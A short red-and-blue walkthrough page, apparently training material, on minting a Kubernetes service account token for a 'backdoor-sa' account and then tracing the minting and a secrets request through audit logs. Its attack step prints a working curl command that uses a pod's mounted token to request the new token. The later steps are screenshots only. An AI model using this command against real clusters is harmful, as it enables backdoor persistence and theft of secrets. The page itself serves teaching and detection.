---
title: "Kubernetes: Minting Tokens"
weight: 8
summary: "Mint a fresh token for a backdoor service account, use it to request secrets, then trace who minted it through the audit logs."
format: "Red and blue walkthrough"
---

## Mint a token

```text
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST \
  https://kubernetes.default.svc/api/v1/namespaces/default/serviceaccounts/backdoor-sa/token \
  -d '{
    "kind": "TokenRequest",
    "apiVersion": "authentication.k8s.io/v1",
    "spec": {
      "expirationSeconds": 3600
    }
  }'
```

## Echo to file

Save the token returned above to a file:

```text
echo "<minted-token>" > token.txt
```

## Request secrets

![screenshot](images/image2.png)

## Validate through the logs who minted the token after finding anomalous secrets request

![screenshot](images/image1.png)

## Identify the secrets request

![screenshot](images/image4.png)
